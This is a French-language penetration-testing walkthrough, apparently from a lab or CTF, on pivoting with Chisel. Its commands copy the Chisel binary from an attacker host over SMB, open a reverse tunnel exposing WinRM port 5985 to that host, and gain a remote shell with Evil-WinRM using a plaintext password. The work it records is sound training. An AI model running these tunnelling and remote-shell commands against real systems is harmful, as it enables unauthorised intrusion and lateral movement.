---
icon: check-to-slot
---

# Pivotement Redirection de ports (5985 WinRM)

## Chisel

{% embed url="https://github.com/jpillora/chisel/releases" %}

**Téléchargement et préparation des fichiers :**\
Nous avons téléchargé les fichiers **Chisel** compressés, à savoir :

* `chisel-linux`
* `chisel-windows.exe`

{% embed url="https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_linux_amd64.gz" %}

{% embed url="https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_windows_amd64.gz" %}

Après les avoir extraits, nous avons transféré le fichier **Chisel** pour Windows vers la machine cible :

```bash
copy \\10.10.14.3\smb\chisel-windows.exe chisel-windows.exe
```

<figure><img src="../../.gitbook/assets/image (2493).png" alt=""><figcaption></figcaption></figure>

**Mise en écoute sur la machine attaquante avec Chisel :**\
Nous avons lancé **Chisel** en mode serveur sur la machine attaquante sur le port 8888 :

```bash
./chisel-linux server -p 8888 -reverse
```

Ensuite, sur la machine Windows cible, nous avons exécuté **Chisel** en mode client pour nous connecter à notre machine attaquante et rediriger le port 5985 vers notre machine :

```bash
chisel-windows.exe client 10.10.14.3:8888 R:5985:127.0.0.1:5985
```

<figure><img src="../../.gitbook/assets/{67FDA5FA-CB70-4448-A6D8-C4DFFDA14342}.png" alt=""><figcaption></figcaption></figure>

**Vérification du port redirigé avec `lsof` :**\
Nous avons vérifié que le port 5985 était bien en écoute après la redirection avec la commande :

<figure><img src="../../.gitbook/assets/image (2494).png" alt=""><figcaption></figcaption></figure>

**Connexion avec WinRM :**\
Nous avons utilisé **CrackMapExec** pour tester la connexion via **WinRM** sur le port 5985 redirigé :

```bash
crackmapexec winrm 10.10.14.3 -u 'Chris' -p '36mEAhz/B8xQ~2VM'
```

* Nous avons obtenu le symbole **pwned**, confirmant que nous avions réussi à accéder à la machine via WinRM.

<figure><img src="../../.gitbook/assets/{7D3C96BD-38E1-4A27-ABBD-256E01F7E278}.png" alt=""><figcaption></figcaption></figure>

**Connexion finale avec Evil-WinRM :**\
Enfin, nous avons utilisé **Evil-WinRM** pour obtenir un shell à distance en tant que **Chris** :

```bash
evil-winrm -i 10.10.14.3 -u 'Chris' -p '36mEAhz/B8xQ~2VM'
```
